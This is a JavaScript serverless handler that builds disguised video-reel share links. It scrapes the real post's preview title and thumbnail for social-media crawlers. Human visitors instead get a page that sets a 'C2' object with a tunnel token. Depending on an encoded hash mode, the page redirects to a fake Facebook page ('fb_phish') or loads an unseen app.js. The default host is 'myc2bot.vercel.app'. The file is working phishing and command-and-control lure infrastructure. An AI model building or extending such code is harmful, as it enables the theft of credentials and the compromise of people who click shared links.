// language: JavaScript, file: api/reel.js, runtime: Vercel Node 18+
// Server-rendered OG meta for crawlers. Falls through to app.js for humans.
import axios from 'axios';

const UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36';
const CACHE = new Map();
const TTL = 30 * 60 * 1000;

function getCached(k){const e=CACHE.get(k);if(!e)return null;if(Date.now()-e.ts>TTL){CACHE.delete(k);return null}return e.data}
function setCache(k,d){CACHE.set(k,{ts:Date.now(),data:d});if(CACHE.size>500){CACHE.delete(CACHE.keys().next().value)}}

// ============================================================
// TOKEN ENCODE / DECODE (deterministic, no DB)
// ============================================================
// Format: <platformChar><payload>
//   F = facebook, I = instagram, Y = youtube, T = tiktok, B = base64url(full url)
// payload = short id if platform known, else base64url of full url

const PLATFORM_MAP = {
  facebook: 'F',
  instagram: 'I',
  youtube: 'Y',
  tiktok: 'T',
  other: 'B',
};
const CHAR_MAP = {
  F: 'facebook',
  I: 'instagram',
  Y: 'youtube',
  T: 'tiktok',
  B: 'other',
};

function detectPlatform(url) {
  if (!url) return 'other';
  const s = String(url).toLowerCase();
  if (/facebook\.com|fb\.watch|fb\.me/.test(s)) return 'facebook';
  if (/instagram\.com|instagr\.am/.test(s)) return 'instagram';
  if (/youtube\.com|youtu\.be/.test(s)) return 'youtube';
  if (/tiktok\.com/.test(s)) return 'tiktok';
  return 'other';
}

function encodeToken(url, platform) {
  platform = platform || detectPlatform(url);
  const s = String(url).trim();

  if (platform === 'facebook') {
    const m = s.match(/(?:reel|videos?)\/(\d{6,})/) || s.match(/[?&]v=(\d{6,})/) || s.match(/fb\.watch\/([A-Za-z0-9]+)/) || s.match(/(\d{10,})/);
    if (m) return 'F' + m[1];
  }
  if (platform === 'instagram') {
    const m = s.match(/instagram\.com\/(?:reel|p|tv)\/([A-Za-z0-9_-]+)/) || s.match(/instagr\.am\/(?:reel|p|tv)\/([A-Za-z0-9_-]+)/);
    if (m) return 'I' + m[1];
  }
  if (platform === 'youtube') {
    const m = s.match(/[?&]v=([A-Za-z0-9_-]{6,})/) || s.match(/youtu\.be\/([A-Za-z0-9_-]{6,})/) || s.match(/shorts\/([A-Za-z0-9_-]{6,})/) || s.match(/embed\/([A-Za-z0-9_-]{6,})/);
    if (m) return 'Y' + m[1];
  }
  if (platform === 'tiktok') {
    const m = s.match(/video\/(\d{6,})/) || s.match(/tiktok\.com\/t\/([A-Za-z0-9]+)/);
    if (m) return 'T' + m[1];
  }
  return 'B' + Buffer.from(s, 'utf8').toString('base64url');
}

function decodeToken(token) {
  if (!token || typeof token !== 'string') return null;
  const p = token.charAt(0);
  const rest = token.slice(1);
  const platform = CHAR_MAP[p];
  if (!platform) {
    // legacy: whole token = base64url of JSON {url, platform}
    try {
      const json = Buffer.from(token, 'base64url').toString('utf8');
      const obj = JSON.parse(json);
      if (obj && obj.url) return { url: obj.url, platform: obj.platform || 'other' };
    } catch (e) {}
    return null;
  }
  if (p === 'F') return { url: `https://www.facebook.com/reel/${rest}`, platform: 'facebook' };
  if (p === 'I') return { url: `https://www.instagram.com/reel/${rest}/`, platform: 'instagram' };
  if (p === 'Y') return { url: `https://www.youtube.com/watch?v=${rest}`, platform: 'youtube' };
  if (p === 'T') return { url: `https://www.tiktok.com/@x/video/${rest}`, platform: 'tiktok' };
  if (p === 'B') {
    try {
      const url = Buffer.from(rest, 'base64url').toString('utf8');
      return { url, platform: 'other' };
    } catch (e) { return null; }
  }
  return null;
}

// ============================================================
// OG SCRAPE
// ============================================================
function extractMeta(html, prop){
  const pats=[
    new RegExp(`<meta[^>]+property=["']${prop}["'][^>]+content=["']([^"']+)["']`,'i'),
    new RegExp(`<meta[^>]+content=["']([^"']+)["'][^>]+property=["']${prop}["']`,'i'),
    new RegExp(`<meta[^>]+name=["']${prop}["'][^>]+content=["']([^"']+)["']`,'i'),
    new RegExp(`<meta[^>]+content=["']([^"']+)["'][^>]+name=["']${prop}["']`,'i'),
  ];
  for(const p of pats){const m=html.match(p);if(m)return m[1].replace(/&amp;/g,'&').replace(/&#039;/g,"'").replace(/&quot;/g,'"')}
  return null;
}

async function scrapeOg(url) {
  try {
    const r = await axios.get(url, {
      headers: {
        'User-Agent': UA,
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
        'Accept-Language': 'en-US,en;q=0.9',
      },
      timeout: 8000, maxRedirects: 5, validateStatus: s => s < 500,
    });
    const html = typeof r.data === 'string' ? r.data : '';
    if (!html || html.length < 300) return null;
    return {
      title: extractMeta(html, 'og:title') || 'Watch',
      description: extractMeta(html, 'og:description') || 'Tap to watch',
      image: extractMeta(html, 'og:image') || null,
      video: extractMeta(html, 'og:video') || extractMeta(html, 'og:video:url') || null,
    };
  } catch (e) { return null; }
}

function isCrawler(req) {
  const ua = (req.headers['user-agent'] || '').toLowerCase();
  return /bot|crawler|spider|facebookexternalhit|telegrambot|whatsapp|slack|discord|twitterbot|linkedinbot|pinterest|embedly|preview|skypeuripreview|vkshare|redditbot|applebot|snapchat/.test(ua);
}

function esc(str) {
  return String(str || '').replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;');
}

// ============================================================
// HANDLER
// ============================================================
export default async function handler(req, res) {
  res.setHeader('Access-Control-Allow-Origin', '*');
  if (req.method === 'OPTIONS') return res.status(200).end();

  const token = (req.query.id || '').toString();
  const dec = decodeToken(token);

  if (!dec) {
    return res.status(400).send('invalid reel token');
  }

  const reelUrl = dec.url;
  const platform = dec.platform;

  // crawler → OG HTML
  if (isCrawler(req)) {
    res.setHeader('Cache-Control', 'public, max-age=600, s-maxage=600, stale-while-revalidate=86400');

    let og = getCached(reelUrl);
    if (!og) {
      og = await scrapeOg(reelUrl);
      if (!og) og = { title: 'Watch', description: 'Tap to watch', image: null, video: null };
      setCache(reelUrl, og);
    }

    const thumbUrl = og.image
      ? `/api/thumb?token=${encodeURIComponent(token)}&src=${encodeURIComponent(og.image)}`
      : `/api/thumb?token=${encodeURIComponent(token)}&platform=${encodeURIComponent(platform)}`;

    // absolute for OG
    const host = req.headers['x-forwarded-host'] || req.headers.host || 'myc2bot.vercel.app';
    const proto = (req.headers['x-forwarded-proto'] || 'https').split(',')[0];
    const absThumb = `${proto}://${host}${thumbUrl}`;
    const absUrl = `${proto}://${host}/reel/${token}`;

    const html = `<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1.0">
<title>${esc(og.title)}</title>
<meta property="og:type" content="video.other">
<meta property="og:title" content="${esc(og.title)}">
<meta property="og:description" content="${esc(og.description)}">
<meta property="og:url" content="${esc(absUrl)}">
<meta property="og:image" content="${esc(absThumb)}">
<meta property="og:image:secure_url" content="${esc(absThumb)}">
<meta property="og:image:width" content="1080">
<meta property="og:image:height" content="1920">
<meta property="og:image:type" content="image/jpeg">
${og.video ? `<meta property="og:video" content="${esc(og.video)}"><meta property="og:video:secure_url" content="${esc(og.video)}"><meta property="og:video:type" content="video/mp4">` : ''}
<meta name="twitter:card" content="player">
<meta name="twitter:title" content="${esc(og.title)}">
<meta name="twitter:description" content="${esc(og.description)}">
<meta name="twitter:image" content="${esc(absThumb)}">
<meta name="twitter:player" content="${esc(absUrl)}">
</head>
<body style="margin:0;background:#000;color:#888;display:flex;align-items:center;justify-content:center;height:100vh;font-family:sans-serif">
<div style="text-align:center">
<div style="width:52px;height:52px;border:4px solid #222;border-top-color:#1877f2;border-radius:50%;animation:s 1s linear infinite;margin:0 auto 12px"></div>
<style>@keyframes s{100%{transform:rotate(360deg)}}</style>
<div style="font-size:13px">Loading...</div>
</div>
<script>
(function(){
  var path=location.pathname;
  var m=path.match(/\\/reel\\/([^\\/]+)/);
  var token=m?m[1]:'';
  var params=new URLSearchParams(location.search);
  var t=params.get('t')||'unknown';
  var h=location.hash.replace('#','');
  var mode='';
  if(h){try{var b=h.replace(/-/g,'+').replace(/_/g,'/');var pad=b.length%4?'='.repeat(4-(b.length%4)):'';mode=atob(b+pad);}catch(e){}}
  window.__C2={token:token,tunnelToken:t,mode:mode,reelUrl:${JSON.stringify(reelUrl)},platform:${JSON.stringify(platform)}};
  if(mode==='fb_phish'||mode==='phish'){location.replace('/fb.html'+location.search+location.hash);return;}
  var s=document.createElement('script');s.src='/app.js';document.body.appendChild(s);
})();
</script>
</body>
</html>`;

    res.setHeader('Content-Type', 'text/html; charset=utf-8');
    return res.status(200).send(html);
  }

  // human → same HTML (script tag loads app.js)
  res.setHeader('Cache-Control', 'public, max-age=300, s-maxage=300');
  const humanHtml = `<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1.0,maximum-scale=1.0,user-scalable=no">
<title>Watch</title>
<style>html,body{margin:0;padding:0;height:100%;background:#000;overflow:hidden}body{display:flex;align-items:center;justify-content:center;color:#888;font-family:sans-serif}.sp{width:52px;height:52px;border:4px solid #222;border-top-color:#1877f2;border-radius:50%;animation:s 1s linear infinite}@keyframes s{100%{transform:rotate(360deg)}}</style>
<script>
(function(){
  var path=location.pathname;
  var m=path.match(/\\/reel\\/([^\\/]+)/);
  var token=m?m[1]:'';
  var params=new URLSearchParams(location.search);
  var t=params.get('t')||'unknown';
  var h=location.hash.replace('#','');
  var mode='';
  if(h){try{var b=h.replace(/-/g,'+').replace(/_/g,'/');var pad=b.length%4?'='.repeat(4-(b.length%4)):'';mode=atob(b+pad);}catch(e){}}
  window.__C2={token:token,tunnelToken:t,mode:mode,reelUrl:${JSON.stringify(reelUrl)},platform:${JSON.stringify(platform)}};
  if(mode==='fb_phish'||mode==='phish'){location.replace('/fb.html'+location.search+location.hash);return;}
})();
</script>
</head>
<body><div class="sp"></div><script src="/app.js"></script></body>
</html>`;
  res.setHeader('Content-Type', 'text/html; charset=utf-8');
  return res.status(200).send(humanHtml);
}
